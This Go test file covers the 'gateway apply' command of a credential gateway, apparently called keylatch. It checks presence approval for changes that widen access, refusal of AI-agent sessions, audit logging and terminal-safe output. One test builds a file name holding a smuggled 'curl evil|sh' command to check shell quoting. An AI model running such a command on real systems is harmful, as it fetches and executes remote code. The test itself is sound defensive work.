package cli

import (
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/keylatch/keylatch/internal/audit"
	"github.com/keylatch/keylatch/internal/config"
	"github.com/keylatch/keylatch/internal/paths"
	"github.com/keylatch/keylatch/internal/presence"
	"github.com/keylatch/keylatch/internal/presence/presencetest"
	"github.com/keylatch/keylatch/internal/testutil"
)

// applyPresenceEnv prepares a gateway that is running, with applyExample
// already applied, and returns what a test needs to watch: the config bytes,
// the service manager and the audit events.
func applyPresenceEnv(t *testing.T, base string) (cfgPath string, mgr *fakeUserManager, events func() []audit.Event) {
	t.Helper()
	home, _ := systemdTestEnv(t)
	mgr = installFakeUserManager(t)
	unitDir := filepath.Join(home, "xdg", "systemd", "user")
	require.NoError(t, os.MkdirAll(unitDir, 0o755))
	require.NoError(t, os.WriteFile(filepath.Join(unitDir, systemdUnitName), []byte("[Unit]\n"), 0o600))
	mgr.outputs["is-active"] = "active\n"
	_, err := runApply(t, "", "-f", writeApplyFile(t, base))
	require.NoError(t, err)
	mgr.calls = nil
	events, _ = capturedAudit(t)
	return paths.DefaultConfig(home), mgr, events
}

func readFile(t *testing.T, p string) string {
	t.Helper()
	b, err := os.ReadFile(p)
	require.NoError(t, err)
	return string(b)
}

func applyDecisions(evs []audit.Event) (reasons []any, fields []any) {
	for _, e := range evs {
		if e.Action == audit.ActionPolicyChange && e.Extra["change"] == "gateway.apply" {
			reasons = append(reasons, e.Extra["reason"])
			fields = append(fields, e.Extra["after"])
		}
	}
	return reasons, fields
}

func withoutRestart(mgr *fakeUserManager) bool {
	for _, c := range mgr.calls {
		if len(c) > 1 && c[1] == "restart" {
			return false
		}
	}
	return true
}

const applyLoopback = `{"schema_version": 1, "listen": "127.0.0.1:7878"}`

var applyAdminOff = strings.Replace(applyExample, `"actions": "read"}`, `"actions": "read"}, "allow_admin_permissions": false`, 1)

func TestGatewayApply_CredentialChangeNeedsPresence(t *testing.T) {
	swap := func(old, repl string) func(string) string {
		return func(s string) string {
			require.Contains(t, s, old)
			return strings.Replace(s, old, repl, 1)
		}
	}
	otherConn := `,
    "other-app": {"mint_policy": {"allow_repos": ["octo/app"]}}`
	cases := []struct {
		name   string
		base   string
		edit   func(string) string
		fields string
	}{
		{"listen", applyExample, swap(`"10.0.2.2:7878"`, `"10.0.2.3:7878"`), "listen"},
		{"allow_source", applyExample, swap(`"10.0.2.9/24"`, `"10.0.2.9/24", "10.0.3.0/24"`), "allow_source"},
		{"allow_any_source", applyLoopback, swap(`"listen": "127.0.0.1:7878"`, `"listen": "10.0.2.2:7878", "allow_any_source": true`), "allow_any_source"},
		{"github_mint", applyExample, func(s string) string {
			s = swap(`"github_mint": "github-app"`, `"github_mint": "other-app"`)(s)
			return swap("    }\n  }\n}", "    }"+otherConn+"\n  }\n}")(s)
		}, "github_mint"},
		{"proxy_static_token", applyExample, swap(`"github_mint"`, `"proxy_static_token": false, "github_mint"`), "proxy_static_token"},
		{"mint policy repos", applyExample, swap(`["octo/app"],
        "permission_ceiling"`, `["octo/app", "octo/tools"],
        "permission_ceiling"`), "mint_policy.allow_repos"},
		{"mint policy ceiling", applyExample, swap(`"contents": "write", "metadata": "read"},
        "max_ttl"`, `"contents": "read", "metadata": "read"},
        "max_ttl"`), "mint_policy.permission_ceiling.contents"},
		{"mint policy ttl", applyExample, swap(`"30m"`, `"20m"`), "mint_policy.max_ttl"},
		{"connection added", applyExample, swap("    }\n  }\n}", "    }"+otherConn+"\n  }\n}"), "connections.other-app"},
		{"proxy listener added", applyExample, swap(`"proxies": [`, `"proxies": [
        {"listen": "10.0.2.2:7880", "installations": [{"owner": "octo", "repositories": ["octo/app"]}]},`), "proxies[10.0.2.2:7880]"},
		{"proxy removed", applyExample, func(s string) string {
			i, j := strings.Index(s, `,
      "proxies"`), strings.LastIndex(s, `]
    }`)
			require.Positive(t, i)
			return s[:i] + "\n" + s[j+1:]
		}, "proxies[10.0.2.2:7879]"},
		{"proxy host", applyExample, swap(`{"listen": "10.0.2.2:7879", "installations"`, `{"listen": "10.0.2.2:7879", "host": "ghe.corp.example", "installations"`), "proxies[10.0.2.2:7879].host"},
		{"allow_private_host", applyPrivateHost, swap(`"allow_private_host": true,`, ``), "allow_private_host"},
		{"installation added", applyExample, swap(`{"owner": "octo", "repositories": ["octo/app", "octo/tools"]},`, `{"owner": "octo", "repositories": ["octo/app", "octo/tools"]},
          {"owner": "third", "repositories": ["third/x"]},`), "installations[third]"},
		{"repository added", applyExample, swap(`"octo/tools"`, `"octo/tools", "octo/more"`), "installations[octo].repositories"},
		{"permission changed", applyExample, swap(`"actions": "read"`, `"actions": "write"`), "installations[otherorg].permissions.actions"},
		{"permission added", applyExample, swap(`"actions": "read"`, `"actions": "read", "issues": "read"`), "installations[otherorg].permissions.issues"},
		{"admin permissions", applyAdminOff, swap(`"actions": "read"}, "allow_admin_permissions": false`, `"actions": "read", "administration": "write"}, "allow_admin_permissions": true`), "allow_admin_permissions"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			testutil.ClearLLMSessionEnv(t)
			cfgPath, mgr, events := applyPresenceEnv(t, tc.base)
			before := readFile(t, cfgPath)
			variant := writeApplyFile(t, tc.edit(tc.base))

			presencetest.Decline(t)
			out, err := runApplyAsIs(t, "", "-f", variant)
			require.Error(t, err, out)
			assert.Equal(t, before, readFile(t, cfgPath), "a refused change writes nothing")
			assert.Empty(t, mgr.calls, "and restarts nothing")
			reasons, fields := applyDecisions(events())
			assert.Equal(t, []any{"no_presence"}, reasons)
			assert.Contains(t, fields[0], tc.fields)

			presencetest.Approve(t)
			out, err = runApplyAsIs(t, "", "-f", variant)
			require.NoError(t, err, out)
			assert.NotEqual(t, before, readFile(t, cfgPath))
			assert.False(t, withoutRestart(mgr), "the running gateway is restarted after the write")
			reasons, fields = applyDecisions(events())
			assert.Equal(t, []any{"no_presence", "granted"}, reasons)
			assert.Contains(t, fields[1], tc.fields)
		})
	}
}

func TestGatewayApply_AgentSessionIsRefusedBeforeAsking(t *testing.T) {
	cfgPath, mgr, events := applyPresenceEnv(t, applyExample)
	before := readFile(t, cfgPath)
	asked := presencetest.Record(t)
	caSetLLMSession(t)

	f := writeApplyFile(t, strings.Replace(applyExample, `"contents": "write", "metadata"`, `"contents": "read", "metadata"`, 1))
	_, err := runApplyAsIs(t, "", "-f", f)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "an AI session cannot do")
	assert.Contains(t, err.Error(), "yourself in a terminal")
	assert.Empty(t, *asked, "an agent is not offered the prompt")
	assert.Equal(t, before, readFile(t, cfgPath))
	assert.Empty(t, mgr.calls)

	evs := events()
	reasons, fields := applyDecisions(evs)
	assert.Equal(t, []any{"ai_session"}, reasons)
	assert.Contains(t, fields[0], "permission_ceiling.contents")
	assert.Contains(t, actions(evs), audit.ActionPresenceDecision)
	for _, e := range evs {
		assert.Empty(t, e.Extra["digest"], "refused before anything was approved")
		assert.Equal(t, audit.OutcomeDenied, e.Outcome)
	}
}

func TestGatewayApply_ReorderedFileNeedsNoPresence(t *testing.T) {
	for name, edit := range map[string]func(string) string{
		"identical file":       func(s string) string { return s },
		"reordered and spaced": reformatApplyExample,
	} {
		t.Run(name, func(t *testing.T) {
			cfgPath, mgr, events := applyPresenceEnv(t, applyExample)
			before := readFile(t, cfgPath)
			asked := presencetest.Record(t)
			caSetLLMSession(t) // would be refused if a presence proof were wanted

			out, err := runApplyAsIs(t, "", "-f", writeApplyFile(t, edit(applyExample)))
			require.NoError(t, err, out)
			assert.Contains(t, out, "no changes")
			assert.Empty(t, *asked)
			assert.Equal(t, before, readFile(t, cfgPath))
			assert.Empty(t, mgr.calls)
			assert.Empty(t, events(), "nothing happened, nothing to record")
		})
	}
}

// reformatApplyExample is applyExample with its keys and list members in
// another order, its permissions listed differently and its whitespace changed.
func reformatApplyExample(string) string {
	return `{"connections":{"github-app":{"proxies":[{"installations":[
{"permissions":{"actions":"read","metadata":"read","pull_requests":"write","contents":"write"},"repositories":["otherorg/service"],"owner":"otherorg"},
{"repositories":["octo/tools","octo/app"],"owner":"octo"}],"listen":"10.0.2.2:7879"}],
"mint_policy":{"max_ttl":"30m","permission_ceiling":{"metadata":"read","contents":"write"},"allow_repos":["octo/app"]}}},
"github_mint":"github-app","allow_source":["10.0.2.9/24"],"listen":"10.0.2.2:7878","schema_version":1}`
}

func TestGatewayApply_DryRunNeverAsks(t *testing.T) {
	cfgPath, mgr, events := applyPresenceEnv(t, applyExample)
	before := readFile(t, cfgPath)
	asked := presencetest.Record(t)
	for _, agent := range []bool{false, true} {
		if agent {
			caSetLLMSession(t)
		}
		out, err := runApplyAsIs(t, "", "-f", writeApplyFile(t, strings.Replace(applyExample, `"30m"`, `"20m"`, 1)), "--dry-run")
		require.NoError(t, err)
		assert.Contains(t, out, "dry run")
		assert.Contains(t, out, "mint_policy.max_ttl")
	}
	assert.Empty(t, *asked)
	assert.Equal(t, before, readFile(t, cfgPath))
	assert.Empty(t, mgr.calls)
	assert.Empty(t, events(), "a dry run records no decision")
}

func TestGatewayApply_AuditNamesFieldsNeverValues(t *testing.T) {
	testutil.ClearLLMSessionEnv(t)
	_, _, events := applyPresenceEnv(t, applyExample)
	presencetest.Approve(t)
	_, err := runApplyAsIs(t, "", "-f", writeApplyFile(t, strings.Replace(applyExample, `"otherorg/service"`, `"otherorg/secretrepo"`, 1)))
	require.NoError(t, err)
	for _, e := range events() {
		if e.Action != audit.ActionPolicyChange {
			continue
		}
		assert.Contains(t, e.Extra["after"], "installations[otherorg].repositories")
		assert.NotContains(t, e.Extra["after"], "secretrepo")
		assert.NotContains(t, e.Extra["reason"], "secretrepo")
	}
}

func applyResults(evs []audit.Event) (outcomes []audit.Outcome, reasons []any) {
	for _, e := range evs {
		if e.Action == audit.ActionPolicyChange && e.Extra["change"] == "gateway.apply.result" {
			outcomes = append(outcomes, e.Outcome)
			reasons = append(reasons, e.Extra["reason"])
		}
	}
	return outcomes, reasons
}

func TestGatewayApply_RecordsHowAnApprovedChangeEnded(t *testing.T) {
	testutil.ClearLLMSessionEnv(t)
	_, _, events := applyPresenceEnv(t, applyExample)
	presencetest.Approve(t)
	_, err := runApplyAsIs(t, "", "-f", writeApplyFile(t, strings.Replace(applyExample, `"30m"`, `"20m"`, 1)))
	require.NoError(t, err)
	outcomes, reasons := applyResults(events())
	assert.Equal(t, []audit.Outcome{audit.OutcomeOK}, outcomes)
	assert.Equal(t, []any{"applied"}, reasons)
}

func TestGatewayApply_ConfigChangedWhileWaitingIsNotOverwritten(t *testing.T) {
	testutil.ClearLLMSessionEnv(t)
	cfgPath, mgr, events := applyPresenceEnv(t, applyExample)
	// The config changes behind the person's back while the prompt is open.
	var concurrent []byte
	r := presencetest.Approver()
	r.Ask = func(presence.Action, string) (bool, error) {
		cfg, err := config.Load(cfgPath)
		require.NoError(t, err)
		cfg.Gateway.MaxBody = 12345
		require.NoError(t, config.Save(cfgPath, cfg))
		concurrent = []byte(readFile(t, cfgPath))
		return true, nil
	}
	t.Cleanup(presence.SetDefault(r))

	_, err := runApplyAsIs(t, "", "-f", writeApplyFile(t, strings.Replace(applyExample, `"30m"`, `"20m"`, 1)))
	require.Error(t, err)
	assert.Contains(t, err.Error(), "changed while")
	assert.Contains(t, err.Error(), "nothing was written")
	assert.Equal(t, string(concurrent), readFile(t, cfgPath), "the other change survives")
	assert.Empty(t, mgr.calls)
	outcomes, reasons := applyResults(events())
	assert.Equal(t, []audit.Outcome{audit.OutcomeError}, outcomes)
	assert.Equal(t, []any{"failed: config_changed"}, reasons)
}

func TestGatewayApply_RefusesWhenTheApprovalCannotBeRecorded(t *testing.T) {
	testutil.ClearLLMSessionEnv(t)
	cfgPath, mgr, _ := applyPresenceEnv(t, applyExample)
	before := readFile(t, cfgPath)
	presencetest.Approve(t)
	prev := openAuditLoggerFn
	openAuditLoggerFn = func() (*audit.Logger, func(), error) { return nil, nil, errors.New("disk full") }
	t.Cleanup(func() { openAuditLoggerFn = prev })

	_, err := runApplyAsIs(t, "", "-f", writeApplyFile(t, strings.Replace(applyExample, `"30m"`, `"20m"`, 1)))
	require.Error(t, err)
	assert.Contains(t, err.Error(), "audit log")
	assert.Equal(t, before, readFile(t, cfgPath))
	assert.Empty(t, mgr.calls)
}

func TestGatewayApply_NothingUntrustedReachesTheTerminalRaw(t *testing.T) {
	testutil.ClearLLMSessionEnv(t)
	_, _, _ = applyPresenceEnv(t, applyExample)
	const esc = "\x1b[31m"
	dir := t.TempDir()
	file := filepath.Join(dir, "evil"+esc+"name.json")
	require.NoError(t, os.WriteFile(file, []byte(strings.Replace(applyExample, `"30m"`, `"20m"`, 1)), 0o600))

	seen := presencetest.Record(t)
	_, err := runApplyAsIs(t, "", "-f", file)
	require.NoError(t, err)
	require.Len(t, *seen, 1)
	assert.NotContains(t, (*seen)[0], "\x1b")
	assert.Contains(t, (*seen)[0], `\x1b[31mname.json`)

	require.NoError(t, os.WriteFile(file, []byte(strings.Replace(applyExample, `"30m"`, `"10m"`, 1)), 0o600))
	caSetLLMSession(t)
	_, err = runApplyAsIs(t, "", "-f", file)
	require.Error(t, err)
	assert.NotContains(t, err.Error(), "\x1b")
	assert.Contains(t, err.Error(), `evil\x1b[31mname.json`)

	_, err = runApplyAsIs(t, "", "-f", filepath.Join(dir, "missing"+esc+".json"))
	require.Error(t, err)
	assert.NotContains(t, err.Error(), "\x1b")
}

func TestTerminalSafe(t *testing.T) {
	assert.Equal(t, `a \x1b[2Jb\nc\u202ed "q" é`, terminalSafe("a \x1b[2Jb\nc\u202ed \"q\" é"))
	assert.Equal(t, `+ listen = "10.0.2.2:7878"`, terminalSafe(`+ listen = "10.0.2.2:7878"`))
}

func TestGatewayApply_PromptIsCappedAndListsWideningFirst(t *testing.T) {
	var diff []string
	for i := 0; i < 100; i++ {
		diff = append(diff, fmt.Sprintf(`- connections.c.mint_policy.allow_repos = ["o/r%d"]`, i))
	}
	diff = append(diff, `+ connections.c.mint_policy.callers = ["x"]`, `+ connections.c.proxies[10.0.0.1:1].installations[o].permissions.contents = "write"`,
		`+ connections.c.proxies[10.0.0.1:1].allow_private_host = true`, `+ allow_source = ["10.0.0.0/8"]`, `+ allow_any_source = true`,
		`- connections.c.mint_policy.deny_owners = ["evil"]`)
	got := strings.Split(promptSummary("gw.json", diff), "\n")
	assert.Equal(t, "Apply gateway settings from gw.json:", got[0])
	assert.Equal(t, []string{
		`+ allow_any_source = true`, `+ allow_source = ["10.0.0.0/8"]`,
		`+ connections.c.proxies[10.0.0.1:1].allow_private_host = true`,
		`+ connections.c.proxies[10.0.0.1:1].installations[o].permissions.contents = "write"`,
		`- connections.c.mint_policy.deny_owners = ["evil"]`,
		`+ connections.c.mint_policy.callers = ["x"]`,
	}, got[1:7], "additions first; removing a deny rule widens")
	require.Len(t, got, 1+maxPromptLines+1)
	assert.Equal(t, "... and 66 more (hidden: 66 × mint_policy.allow_repos (-)); run it with --dry-run to see them all", got[len(got)-1])
}

func TestGatewayApply_WideningLineIsNotBuriedBehindNarrowing(t *testing.T) {
	var diff []string
	for i := 0; i < 45; i++ {
		diff = append(diff, fmt.Sprintf(`- connections.c.proxies[10.0.0.1:1].installations[o].repositories = ["o/r%d"]`, i))
	}
	diff = append(diff, `+ connections.c.mint_policy.max_ttl = "1h0m0s"`, `+ github_mint = "other"`)
	got := promptSummary("gw.json", diff)
	assert.Contains(t, got, `+ github_mint = "other"`)
	assert.Contains(t, got, `+ connections.c.mint_policy.max_ttl = "1h0m0s"`)
	assert.Contains(t, got, "hidden: 7 × proxies[].installations[].repositories (-)")
}

func TestGatewayApply_PromptLinesAreBounded(t *testing.T) {
	long := strings.Repeat("a", 500)
	got := promptSummary("gw.json", []string{`+ connections.c.mint_policy.allow_repos = ["` + long + `"]`, `+ ` + strings.Repeat("k", 300) + ` = "v"`})
	for _, l := range strings.Split(got, "\n")[1:] {
		assert.LessOrEqual(t, len([]rune(l)), maxPromptWidth, l)
	}
	assert.Contains(t, got, "…")
	assert.Less(t, len(got), 600)
}

func TestGatewayApply_AgentRefusalQuotesThePathForTheShell(t *testing.T) {
	cfgPath, _, _ := applyPresenceEnv(t, applyExample)
	_ = cfgPath
	caSetLLMSession(t)
	dir := t.TempDir()
	file := filepath.Join(dir, "x; curl evil|sh #'.json")
	require.NoError(t, os.WriteFile(file, []byte(strings.Replace(applyExample, `"30m"`, `"20m"`, 1)), 0o600))
	_, err := runApplyAsIs(t, "", "-f", file)
	require.Error(t, err)
	quoted := "'" + strings.ReplaceAll(file, "'", `'\''`) + "'"
	assert.Contains(t, err.Error(), "apply -f "+quoted+" --dry-run")
	assert.NotContains(t, err.Error(), "-f "+file)
	assert.Equal(t, "plain/gateway.json", shellArg("plain/gateway.json"))
}

func TestGatewayApply_ReadErrorAfterApprovalIsNotReportedAsAChange(t *testing.T) {
	testutil.ClearLLMSessionEnv(t)
	cfgPath, _, events := applyPresenceEnv(t, applyExample)
	r := presencetest.Approver()
	r.Ask = func(presence.Action, string) (bool, error) {
		require.NoError(t, os.WriteFile(cfgPath, []byte("{not json"), 0o600))
		return true, nil
	}
	t.Cleanup(presence.SetDefault(r))
	_, err := runApplyAsIs(t, "", "-f", writeApplyFile(t, strings.Replace(applyExample, `"30m"`, `"20m"`, 1)))
	require.Error(t, err)
	assert.Contains(t, err.Error(), "cannot be read again")
	assert.NotContains(t, err.Error(), "changed while")
	_, reasons := applyResults(events())
	assert.Equal(t, []any{"failed: config_unreadable"}, reasons)
}

func TestGatewayApply_RestartFailureIsRecordedAsWritten(t *testing.T) {
	testutil.ClearLLMSessionEnv(t)
	_, mgr, events := applyPresenceEnv(t, applyExample)
	prev := systemctlRunFunc
	systemctlRunFunc = func(args ...string) ([]byte, error) {
		if args[0] == "restart" {
			return []byte("boom"), errors.New("exit status 1")
		}
		return prev(args...)
	}
	t.Cleanup(func() { systemctlRunFunc = prev })
	_ = mgr
	presencetest.Approve(t)
	_, err := runApplyAsIs(t, "", "-f", writeApplyFile(t, strings.Replace(applyExample, `"30m"`, `"20m"`, 1)))
	require.Error(t, err)
	outcomes, reasons := applyResults(events())
	assert.Equal(t, []audit.Outcome{audit.OutcomeError}, outcomes)
	assert.Equal(t, []any{"failed: restart_failed (config written)"}, reasons)
}

func TestGatewayApply_AuditFieldListKeepsTheMostRelevantNames(t *testing.T) {
	var diff []string
	for i := 0; i < 60; i++ {
		diff = append(diff, fmt.Sprintf(`+ connections.c.mint_policy.max_ttl%02d = "1m"`, i))
	}
	diff = append(diff, `+ allow_source = ["10.0.0.0/8"]`, `+ connections.c.proxies[`+strings.Repeat("z", 200)+`].host = "h"`)
	got := namedSettings(changedSettings(diff))
	assert.True(t, strings.HasPrefix(got, "allow_source, "), got)
	assert.Contains(t, got, "proxies[")
	assert.True(t, strings.HasSuffix(got, "and 12 more"), got)
	assert.NotContains(t, got, strings.Repeat("z", 130), "a name is cut")
	assert.Equal(t, "a, b", namedSettings([]string{"a", "b"}))
}

// Every setting of the config types apply manages must show up in the
// difference apply prints and gates on: a new field that managedLines does not
// carry would change the gateway without a prompt.
func TestManagedLinesCoverEveryManagedField(t *testing.T) {
	fill := func(v reflect.Value) { fillNonZero(t, v) }
	build := func() config.Config {
		var svc config.GatewayServiceConfig
		var pol config.GitHubAppMintPolicy
		var px config.GitHubProxyPolicy
		var in config.GitHubInstallationPolicy
		fill(reflect.ValueOf(&svc).Elem())
		fill(reflect.ValueOf(&pol).Elem())
		fill(reflect.ValueOf(&px).Elem())
		fill(reflect.ValueOf(&in).Elem())
		px.Installations = []config.GitHubInstallationPolicy{in}
		return config.Config{
			Gateway: &config.GatewayConfig{Service: &svc},
			Connections: map[string]config.ConnectionPolicy{"c": {
				Mint:  &config.MintPolicy{GitHubApp: &pol},
				Proxy: &config.ProxyPolicy{GitHub: []config.GitHubProxyPolicy{px}},
			}},
		}
	}
	full := managedLines(build())
	targets := map[string]func(config.Config) reflect.Value{
		"GatewayServiceConfig": func(c config.Config) reflect.Value { return reflect.ValueOf(c.Gateway.Service).Elem() },
		"GitHubAppMintPolicy":  func(c config.Config) reflect.Value { return reflect.ValueOf(c.Connections["c"].Mint.GitHubApp).Elem() },
		"GitHubProxyPolicy": func(c config.Config) reflect.Value {
			return reflect.ValueOf(&c.Connections["c"].Proxy.GitHub[0]).Elem()
		},
		"GitHubInstallationPolicy": func(c config.Config) reflect.Value {
			return reflect.ValueOf(&c.Connections["c"].Proxy.GitHub[0].Installations[0]).Elem()
		},
	}
	for name, pick := range targets {
		typ := pick(build()).Type()
		require.Equal(t, name, typ.Name())
		for i := 0; i < typ.NumField(); i++ {
			t.Run(name+"."+typ.Field(i).Name, func(t *testing.T) {
				c := build()
				f := pick(c).Field(i)
				f.Set(reflect.Zero(f.Type()))
				assert.NotEqual(t, full, managedLines(c), "managedLines ignores %s.%s: add it to managedLines and exportApplyFile", name, typ.Field(i).Name)
			})
		}
	}
}

func fillNonZero(t *testing.T, v reflect.Value) {
	t.Helper()
	switch v.Kind() {
	case reflect.String:
		v.SetString("x")
	case reflect.Bool:
		v.SetBool(true)
	case reflect.Int, reflect.Int64:
		v.SetInt(60)
	case reflect.Pointer:
		v.Set(reflect.New(v.Type().Elem()))
		fillNonZero(t, v.Elem())
	case reflect.Slice:
		v.Set(reflect.MakeSlice(v.Type(), 1, 1))
		fillNonZero(t, v.Index(0))
	case reflect.Map:
		v.Set(reflect.MakeMap(v.Type()))
		k, e := reflect.New(v.Type().Key()).Elem(), reflect.New(v.Type().Elem()).Elem()
		fillNonZero(t, k)
		fillNonZero(t, e)
		v.SetMapIndex(k, e)
	case reflect.Struct:
		for i := 0; i < v.NumField(); i++ {
			fillNonZero(t, v.Field(i))
		}
	default:
		t.Fatalf("fillNonZero: unsupported kind %s", v.Kind())
	}
}
